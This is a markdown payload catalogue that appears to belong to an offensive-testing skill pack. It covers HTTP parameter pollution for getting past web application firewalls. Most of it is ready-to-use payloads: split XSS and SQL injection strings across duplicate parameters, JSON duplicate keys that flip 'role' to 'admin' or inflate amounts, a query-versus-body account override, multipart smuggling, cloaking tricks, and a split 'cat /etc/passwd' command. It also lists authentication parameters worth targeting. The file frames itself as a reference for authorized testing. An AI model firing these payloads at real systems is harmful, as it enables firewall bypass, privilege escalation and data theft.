# HPP / Parameter-Pollution Arsenal — `godmode-parameter-pollution`

Exhaustive per-stack pollution payloads and split-injection catalogue. **Authorized testing only** — deliver a benign marker, not a destructive action. `SKILL.md` carries the curated subset.

---

## 1. Duplicate-parameter resolution (verify empirically, then pick the technique)

| Stack / parser | `?p=a&p=b` → | Sees both via | Pollution technique |
|---|---|---|---|
| ASP.NET / IIS `HttpUtility.ParseQueryString` | `a,b` (comma-join) | — | **payload splitting** |
| PHP / Apache | `b` (last) | — | WAF-vs-app last-wins mismatch |
| JSP / Tomcat, Spring `getParameter()` | `a` (first) | `getParameterValues()` | first-wins mismatch |
| Python Flask `request.args.get` | `a` (first) | `getlist()` | first-wins mismatch |
| Python Django `GET[...]` | `b` (last) | `getlist()` | last-wins mismatch |
| Node Express (`qs`) | `['a','b']` (array) | — | array/type confusion |
| Go `net/http` `r.FormValue` | `a` (first) | `r.Form[...]` | first-wins mismatch |
| Ruby Rails / Rack | `b` (last) | — | `;` cloaking, `p[]` array |
| Perl CGI / mod_perl | varies | — | verify |

## 2. ASP.NET comma-join split (the 2025 Ethiack technique)

```text
# HttpUtility.ParseQueryString joins dupes with commas; JS treats commas as expression separators.
# Each fragment alone looks benign; ASP.NET rebuilds the signature the WAF never saw whole.
?q=1'&q=alert(document.domain)&q='2            -> reflected JS string: 1',alert(document.domain),'2
?q=<svg&q=onload=alert(1)&q=>                   -> tag split across params
?name=<img src=x&name=onerror=alert(1)>         -> attribute split
# Reporting figure: basic injection ~17.6% WAF bypass -> ~70.6% with pollution splitting.
```

Only where the stack comma-joins (ASP.NET / classic ASP) **and** the sink reassembles into one executable value. Inert on array-based stacks.

## 3. JSON pollution

```json
// duplicate keys (WAF and app may select different ones: first vs last)
{"role":"user","role":"admin"}
{"amount":1,"amount":1000000}
{"isAdmin":false,"isAdmin":true}

// scalar -> array/type confusion (app expects scalar, sees array)
{"username":"admin","username":["admin","x"]}
{"filter":"active"}            // baseline
{"filter":["active","' OR 1=1-- -"]}
{"id":"1"}  vs  {"id":{"$ne":null}}     // also NoSQL operator injection (godmode-sqli)

// nested-structure / whitespace tricks to confuse the WAF's JSON model (WAFFLED)
{"a":   "clean"  ,"a":"<payload>"}
{"a":"clean"}​{"a":"<payload>"}          // trailing garbage / dual objects some parsers accept
```

## 4. Query-vs-body and location override

```http
POST /transfer?account=victim HTTP/1.1
Content-Type: application/x-www-form-urlencoded

account=attacker&amount=1
```

```text
# Variants to test precedence:
same name in URL + form body          same name in body + JSON (mixed content-type)
same name in cookie + query           same name in header + body
# The app may trust one location while the WAF inspects the other.
```

## 5. Multipart smuggling (WAFFLED, 2025)

```http
POST /api HTTP/1.1
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="p"

clean
--X
Content-Disposition: form-data; name="p"

<payload>
--X--
```

```text
# Boundary/parsing edge cases that make the WAF skip the real part:
- duplicate "name" in Content-Disposition
- boundary with trailing spaces / odd casing of "Content-Disposition"
- nested boundary or charset= tricks in the part header
- LF-only vs CRLF line endings between the WAF's and app's multipart parsers
```

## 6. Parameter cloaking (per stack)

```text
Rails/Rack ';' delimiter:   /path?utm=1;malicious=payload
Encoded '&':                /path?a=1%26malicious=payload
Array notation:             /path?p[]=admin&p[]=user         (Rails/PHP build an array)
Semicolon in PHP (legacy):  /path?a=1;b=2
Extra leading '&':          /path?&malicious=payload
```

Pairs with `godmode-web-cache-poisoning` (slip an unkeyed param into a cached response).

## 7. Split other injections across duplicates

```text
# Split SQLi (sink concatenates comma-joined value):
?id=1&id=UNION&id=SELECT&id=password&id=FROM&id=users     (ASP.NET comma-join -> "1,UNION,SELECT,...")
# Split XSS:
?x=<script&x=>alert(1)<&x=/script>
# Split command (where a sink joins):
?cmd=cat&cmd=/etc/passwd
```

Confirm the sink reassembles the fragments into one parsable/executable value — otherwise splitting is inert.

## 8. Auth/logic override targets

```text
role, isAdmin, is_admin, admin, account, user_id, uid, amount, price, qty, quantity,
redirect, next, returnTo, callback, state, step, status, verified, 2fa, otp_verified
# Pollute these to override a value the app trusts from one location while the WAF inspects another.
```

## 9. Safe-PoC markers

```text
XSS via split:   alert(document.domain)         (not a credential stealer)
SQLi via split:  version() / @@version          (read-only)
logic override:  show the privileged value returned when you cloak role/account
# Capture: clean payload BLOCKED by WAF vs polluted payload SUCCEEDS — that contrast is the finding.
```
